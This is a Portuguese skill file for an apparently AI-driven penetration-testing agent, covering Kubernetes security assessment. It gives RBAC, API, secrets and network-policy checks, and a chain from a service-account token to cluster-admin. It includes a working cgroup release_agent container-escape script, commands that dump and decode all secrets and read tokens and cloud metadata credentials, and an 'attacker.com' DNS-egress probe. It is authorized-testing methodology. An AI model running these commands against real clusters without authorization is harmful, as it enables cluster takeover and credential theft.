---
name: kubernetes
description: Avaliação de cluster Kubernetes - RBAC, exposição de API server/kubelet/etcd, escape de container, network policy, segredos e supply chain, encadeando achado em achado até a tomada do cluster
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# Teste de Segurança em Kubernetes

> Uso autorizado e nada além disso. O que está aqui só vale para o que o escopo/RoE
> carregado em ``anubis.guard`` permite. Caiu num cluster ou namespace fora de escopo? Para
> na hora.

## Quando usar
Puxe esta skill quando você tem acesso direto a um cluster Kubernetes para avaliar: RBAC, exposição de API, escape de container, network policy, segredo e supply chain. Quando o alcance ao Kubernetes passar por SSRF na aplicação, vá pela skill ssrf em vez de assumir acesso direto.

## Pré-requisitos / escopo
- Engajamento com escopo e autorização válidos (``anubis.guard.scope``); confirme que o
  alvo está in-scope antes do primeiro comando, e trate namespace de outro time como
  potencialmente fora de escopo até o RoE dizer o contrário.
- Sandbox de pé; proxy de evidência rodando sempre que houver tráfego HTTP para gravar.
- Perfil de ruído e budget já escolhidos (``quiet``/``balanced``/``aggressive``), ciente de
  que criar pod e fazer exec deixam rastro no audit log do API server.

## Procedimento
A superfície de um cluster vive em quatro lugares: API server, kubelet, etcd e a config dos workloads. Má configuração em RBAC, network policy e security context é o pão de cada dia, e quase nunca fica isolada: encadeia rápido em escalonamento de privilégio, movimento lateral e tomada do cluster. O método abaixo parte do contexto de auth que você já tem na mão e sobe degrau por degrau, sem pular etapa.

### Superfície de ataque

**Componentes**
- API server (porta 6443, ou 443 em alguns setups)
- API do kubelet (10250 autenticada; 10255 read-only, já depreciada)
- etcd (2379/2380, onde mora todo o estado do cluster, segredo incluído)
- Endpoint de metadata do provedor de nuvem, alcançável de dentro dos pods
- Container runtime (containerd, CRI-O) acessível pelo socket
- Sidecar de service mesh e ingress controller

**Pontos de entrada**
- API server exposto com auth fraca ou anônima
- Pod comprometido com token de service account montado dentro dele
- Runner de CI/CD carregando credencial do cluster (kubeconfig, token IRSA)
- UI de gestão exposta (Kubernetes Dashboard, Rancher, ArgoCD)
- Acesso no nível do node por SSH, metadata de instância de nuvem ou escape de container

**Métodos de autenticação**
- Token de service account (fica em `/var/run/secrets/kubernetes.io/serviceaccount/token`)
- Certificado de cliente (kubeconfig, comum em CI/CD, home dir e storage de nuvem)
- Token OIDC, token de webhook, mapeamento IAM-para-K8s do provedor (EKS IRSA, GKE Workload Identity)
- Acesso anônimo (ligado por default; a requisição sem auth vira `system:anonymous` / `system:unauthenticated` e só carrega a permissão RBAC explicitamente vinculada, como role pública de discovery/info)

### Vulnerabilidades principais

#### RBAC mal configurado

- Verb ou resource curinga numa ClusterRole/Role: `verbs: ["*"]`, `resources: ["*"]`
- `cluster-admin` colado numa service account que não tinha por que ter
- Pod com `automountServiceAccountToken: true` (o default) sem precisar falar com a API
- Grupo `system:anonymous` ou `system:unauthenticated` amarrado a uma role permissiva
- Role que concede os verbs `escalate`, `bind` ou `impersonate`, cada um uma rampa própria de privilégio

**Teste:**
```
kubectl auth can-i --list
kubectl auth can-i create pods --as=system:serviceaccount:default:default
kubectl get clusterrolebindings -o json | jq '.items[] | select(.subjects[]?.name == "system:anonymous")'
```

#### APIs expostas

- API server com `--anonymous-auth=true` e RBAC frouxo para o anônimo
- Porta read-only 10255 do kubelet servindo `/pods`, `/spec` e `/stats` sem auth
- etcd sem autenticação por certificado, acessível com `etcdctl get / --prefix --keys-only`
- Kubernetes Dashboard com skip-login ligado ou token default no lugar
- Endpoint de métrica (`/metrics`, `/debug/pprof`) vazando estado interno do processo

**Teste:**
```
curl -sk https://<api-server>:6443/api/v1/namespaces
curl -s http://<node-ip>:10255/pods
curl -s http://<node-ip>:10255/metrics
```

#### Escape de container

- `privileged: true` no securityContext entrega todas as capabilities Linux e acesso a device
- `hostPID: true` expõe o `/proc` dos processos do host e abre o `nsenter` para o namespace do host
- `hostNetwork: true` joga o pod direto na stack de rede do host
- Socket de Docker/containerd montado dentro do pod (`/var/run/docker.sock`, `/run/containerd/containerd.sock`)
- `CAP_SYS_ADMIN` com AppArmor unconfined libera escape de mount namespace pelo cgroup release_agent
- Mount `hostPath` gravável apontando para `/`, `/etc` ou `/var/run`

**Teste:**
```
# Verifica se roda privilegiado
cat /proc/1/status | grep -i cap
# Lista processos do host via hostPID
ls /proc/*/cmdline 2>/dev/null | head -20
# Verifica sockets montados
ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
# Escape por cgroup v1 release_agent (privileged + CAP_SYS_ADMIN)
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/exploit.sh" > /tmp/cgrp/release_agent
echo '#!/bin/sh' > /exploit.sh && echo "ps aux > $host_path/out" >> /exploit.sh && chmod +x /exploit.sh
sh -c 'echo $$ > /tmp/cgrp/x/cgroup.procs'
```

#### Lacunas de network policy

- Sem nenhum objeto NetworkPolicy, todo tráfego pod-a-pod passa liberado por default
- Falta de policy de egress, deixando o pod alcançar metadata da nuvem, C2 externo ou serviço interno
- Policy que casa por label de namespace mas não se protege de label-squatting
- DNS (porta 53 UDP/TCP) muitas vezes isento da regra de egress, o que abre DNS tunneling

**Teste:**
```
kubectl get networkpolicies --all-namespaces
# De dentro de um pod, testa alcance lateral
curl -s http://<other-pod-ip>:<port>/
curl -s http://169.254.169.254/latest/meta-data/
nslookup attacker.com
```

#### Gestão de segredos

- Secret guardado em base64 no etcd (sem criptografia em repouso, que é o default)
- Secret injetado por variável de ambiente, visível em `/proc/*/environ`, `docker inspect` e crash dump
- ConfigMap carregando credencial, API key ou connection string
- Token de service account automontado num pod que nunca encosta na API
- Secret de release do Helm com os values completos do chart, credencial inclusa

**Teste:**
```
kubectl get secrets --all-namespaces -o json | jq '.items[].metadata.name'
kubectl get secret <name> -o json | jq '.data | map_values(@base64d)'
env | grep -iE 'password|key|token|secret|credential'
cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

#### Workload mal configurado

- Container rodando como root (`runAsUser: 0`, ou simplesmente sem securityContext)
- Falta de `readOnlyRootFilesystem: true`, deixando o rootfs gravável
- Sem resource limit, o que abre exaustão de recurso e DoS de noisy neighbor
- `allowPrivilegeEscalation: true` (o default)
- Falta de `seccompProfile` ou de anotação AppArmor

**Teste:**
```
kubectl get pods -o json | jq '.items[].spec.containers[].securityContext'
kubectl get pods -o json | jq '.items[] | select(.spec.containers[].securityContext.privileged == true) | .metadata.name'
```

#### Riscos de supply chain

- Imagem de registry público sem pin por digest (a tag `:latest` muda embaixo de você)
- Nenhuma assinatura de imagem nem admission policy no caminho (Kyverno, OPA Gatekeeper, Sigstore)
- Init container ou injetor de sidecar puxando imagem de origem não confiável
- Chart Helm de repositório não verificado, carregando hook de post-install
- Pipeline de CI/CD com acesso amplo ao cluster e sem scan de imagem antes do deploy

**Teste:**
```
kubectl get pods -o json | jq '.items[].spec.containers[].image' | grep -v '@sha256'
kubectl get pods -o json | jq '.items[].spec.containers[].image' | grep ':latest'
```

### Técnicas de bypass

**Reuso de token**
- O token de service account de um pod alcança qualquer objeto de API que a SA tenha permissão de tocar
- Token de sistema de CI/CD quase sempre vem com acesso largo (deploy, create, delete)
- Token expirado às vezes ainda passa, quando a verificação de validade está mal configurada

**Manipulação de label**
- Se o RBAC ou a NetworkPolicy casam por label e o atacante consegue definir label no próprio pod, ele passa por baixo da restrição
- Label de namespace usado para admission control vira alvo quando o atacante tem `update` em namespaces

**Bypass de admission webhook**
- Requisição dry-run passa por cima de webhook mutating
- Alguns webhooks só olham grupos de API específicos, deixando os outros descobertos
- Webhook com `failurePolicy: Ignore` deixa a validação cair em silêncio toda vez que ele falha

**Acesso direto ao kubelet**
- A API do kubelet na 10250 aceita comando sem passar pelo API server
- Alcançando o kubelet de um node, você faz exec em qualquer pod daquele node
- Checagem de acesso anônimo ao kubelet: `curl -sk https://<node>:10250/runningpods/`

### Metodologia de teste

1. **Enumerar acesso** - descubra o contexto de auth atual: `kubectl auth whoami`, `kubectl auth can-i --list`
2. **Mapear o cluster** - namespace, pod, service, node e label: `kubectl get all -A`
3. **Checar RBAC** - ClusterRoleBinding e RoleBinding com concessão permissiva demais
4. **Sondar APIs** - veja o que você alcança de API server, kubelet, etcd e dashboard do seu contexto
5. **Inspecionar workloads** - securityContext, hostPID/hostNetwork, mount e tag de imagem
6. **Testar alcance de rede** - de um pod comprometido, sonde outros pod, service, metadata e host externo
7. **Extrair segredos** - secret, env var, token montado e values de release do Helm
8. **Escalar** - encadeie: token de SA + RBAC permissivo -> criar pod privilegiado -> acesso ao node -> cluster-admin
9. **Benchmark** - `kube-bench` (CIS), `kubesec` (hardening de workload), `trivy` (CVE de imagem)

### Validação

1. Acesso a recurso além do que o papel deveria ver (leitura de secret cross-namespace, exec em pod de outro time)
2. Caminho de escalonamento do acesso inicial até permissão elevada (token de SA -> cluster-admin), passo a passo
3. Extração real de credencial (token, kubeconfig), confirmando que ela de fato dá o nível de acesso alegado
4. Em escape de container, leitura do filesystem do host ou visão de processo do host, sem nenhuma ação destrutiva
5. Buraco de NetworkPolicy comprovado com conexão que fechou cross-namespace ou até o endpoint de metadata

### Falsos positivos

- `kubectl auth can-i` respondendo `yes` para uma SA que um admission controller ou policy OPA barra na prática
- Porta 10250 do kubelet alcançável mas respondendo 401/403, sinal de que a auth está no lugar
- NetworkPolicy ausente num namespace cujo CNI já aplica default-deny (caso do Calico GlobalNetworkPolicy)
- Token de service account montado mas nunca usado, com admission controller bloqueando o abuso
- Imagem com tag `:latest` porém puxada de registry privado que tem tag imutável ligada

### Impacto

- Tomada completa do cluster a partir de um único binding RBAC ou de uma SA mal configurada
- Movimento lateral entre namespace e workload pela comunicação pod-a-pod
- Comprometimento da conta de nuvem pela metadata alcançada dos pods (chave AWS, token GCP, MSI Azure)
- Ataque de supply chain por imagem base comprometida ou hook de chart Helm
- Exfiltração de dado de secret, ConfigMap e volume persistente
- Negação de serviço por exaustão de recurso num cluster sem resource quota

### Dicas práticas

1. Abra sempre com `kubectl auth can-i --list` para medir seu raio de explosão antes de sair sondando
2. O token de service account em `/var/run/secrets/` é o primeiro pivô de qualquer pod que você comprometer
3. Teste o endpoint de metadata logo cedo - credencial de nuvem saindo de um pod é o atalho mais rápido para cluster-admin
4. Olhe o que você alcança no namespace `kube-system` - os controllers de lá costumam ter permissão equivalente a cluster-admin
5. A saída do `kube-bench` é barulhenta, mas aponta as falhas de benchmark CIS que de fato pesam
6. Escape por cgroup release_agent exige `CAP_SYS_ADMIN` (via `privileged: true` ou concessão explícita) somado a confinamento AppArmor/seccomp frouxo
7. O secret de release do Helm (`sh.helm.release.v1.*`) no `kube-system` quase sempre traz credencial embutida nos values do chart
8. DNS de dentro de um pod denuncia os nomes de serviço: `dig +short SRV *.*.svc.cluster.local`
9. Ao testar RBAC, use impersonation com `--as=` para ver o que outras SAs conseguem fazer sem precisar do token delas

### Resumo

Falha em Kubernetes quase nunca fica sozinha: um binding de role mal feito ou uma network policy ausente abre movimento lateral, que leva à extração de segredo, que leva à credencial de nuvem. Teste a cadeia inteira, não achado solto. Parta do contexto de auth que você tem, enumere o que ele alcança e suba degrau por degrau.

## Evidência a capturar
- Requisição e resposta HTTP na íntegra (o par request/response gravado pelo proxy),
- PoC mínimo que roda de ponta a ponta, com o passo a passo exato de reprodução,
- Resultado observado que prova o impacto: dado vazado, código executado ou controle contornado.

## Saída esperada
Findings verificados (status ``verified``/``reproducible``), cada um com severidade, CVSS, classificação OWASP e a evidência vinculada.
